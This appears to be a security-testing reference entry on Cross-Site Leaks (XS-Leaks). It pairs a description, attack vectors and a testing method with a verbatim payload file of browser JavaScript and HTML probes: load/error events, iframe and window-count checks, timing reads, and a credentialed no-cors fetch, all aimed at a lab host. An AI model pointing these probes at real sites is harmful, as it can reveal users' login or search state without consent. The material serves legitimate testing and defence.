<!-- status: done -->
## WEB-HUNT-60 · Cross-Site Leaks (XS-Leaks) {#web-hunt-60}

> **Source — OWASP-Hunting v1.0.2** · repo category `XS-Leaks` · group *Browser & protocol*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]

### In plain English [SRB]
Cross-site leaks infer small cross-origin facts (is the user logged in, did a search match) via side channels the browser allows.

### Description
XS-Leaks infer otherwise unreadable cross-origin state through observable browser behavior such as load events, timing, framing and window relationships. The leak must distinguish a protected state, not merely identify that a URL exists.

### Common Attack Vectors
- Resource load/error differences
- Cache and response timing differences
- Frame counts and window references
- Cross-origin framing and navigation behavior
- Redirect-dependent state differences
- Origin isolation and resource embedding policy gaps

### Testing Approach
Build a controlled target with two known states containing synthetic data and a separate probe origin. Use the same browser/version, network conditions and cookie policy for both controls. Repeat small, bounded samples, randomize state order and compare distributions before attributing a timing difference to secret state. Most snippets below are independent fixtures, not universally working leaks.

Browser restrictions may suppress events, timing details, cookies or frame access. That is a valid negative result. Resource Timing fields require the relevant Timing-Allow-Origin permissions; missing detail is not evidence of secret data. Do not use CORS access to read a response and call that an XS-Leak. Demonstrate the protected inference without reading the response body.

### References
- [XS-Leaks Wiki](https://xsleaks.dev/)
- [OWASP XS Leaks Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XS_Leaks_Cheat_Sheet.html)

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>xs-leaks-payloads.txt</code> — 41 lines [OWASP-Hunting]</summary>

~~~~text
# XS-Leaks Testing Payloads
# Independent browser snippets for controlled two-state fixtures. No response-body access is assumed.

const xsImage = new Image(); xsImage.onload = () => console.log('xs-image-load'); xsImage.onerror = () => console.log('xs-image-error'); xsImage.src = 'https://app.example.test/xs-lab/avatar-state';
<img src="https://app.example.test/xs-lab/avatar-state" onload="console.log('xs-html-load')" onerror="console.log('xs-html-error')">

# Script load/error controls: MIME type, CSP and nosniff can change the result independently of login state
const xsScript = document.createElement('script'); xsScript.onload = () => console.log('xs-script-load'); xsScript.onerror = () => console.log('xs-script-error'); xsScript.src = 'https://app.example.test/xs-lab/script-state'; document.head.append(xsScript);

# Stylesheet event controls; do not attempt to read cross-origin cssRules
const xsStyle = document.createElement('link'); xsStyle.rel = 'stylesheet'; xsStyle.onload = () => console.log('xs-style-load'); xsStyle.onerror = () => console.log('xs-style-error'); xsStyle.href = 'https://app.example.test/xs-lab/style-state'; document.head.append(xsStyle);

<iframe id="xs-frame" src="https://app.example.test/xs-lab/frame-state" onload="console.log('xs-frame-loaded')"></iframe>
<iframe id="xs-frame-redirect" src="https://app.example.test/xs-lab/login-redirect"></iframe>

const xsWindow = window.open('https://app.example.test/xs-lab/frame-count', 'xs-lab-window');
setTimeout(() => { try { console.log('xs-window-length', xsWindow ? xsWindow.length : 'popup-blocked'); } catch (error) { console.log('xs-window-length-blocked', error.name); } }, 500);

# Window isolation observation; COOP can sever the opener relationship
setTimeout(() => { try { console.log('xs-window-closed', xsWindow ? xsWindow.closed : 'no-reference'); } catch (error) { console.log('xs-window-closed-blocked', error.name); } }, 750);

performance.clearResourceTimings();
const xsTimingImage = new Image(); xsTimingImage.src = 'https://app.example.test/xs-lab/timing-image';
setTimeout(() => console.table(performance.getEntriesByName('https://app.example.test/xs-lab/timing-image').map(entry => ({duration:entry.duration,transferSize:entry.transferSize,encodedBodySize:entry.encodedBodySize}))), 1000);

# Coarse load timing: one sample is a control, never statistical evidence on its own
const xsStart = performance.now(); const xsTimed = new Image(); xsTimed.onload = xsTimed.onerror = () => console.log('xs-elapsed-ms', performance.now() - xsStart); xsTimed.src = 'https://app.example.test/xs-lab/cache-state';

# Fetch no-cors control: opaque responses cannot reveal status/body and cookie policy still applies
fetch('https://app.example.test/xs-lab/opaque-state',{mode:'no-cors',credentials:'include'}).then(response => console.log('xs-opaque-control',response.type,response.status));

https://app.example.test/xs-lab/search?query=XS_SYNTHETIC_PRESENT
https://app.example.test/xs-lab/search?query=XS_SYNTHETIC_ABSENT
https://app.example.test/xs-lab/redirect-state?fixture=xs-a
https://app.example.test/xs-lab/redirect-state?fixture=xs-b

# Controlled target response headers; compare the same browser probe across policy variants
Cross-Origin-Resource-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Security-Policy: frame-ancestors 'none'
Cache-Control: private, no-store
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `XS-Leaks` (README + xs-leaks-payloads.txt), MIT-licensed.
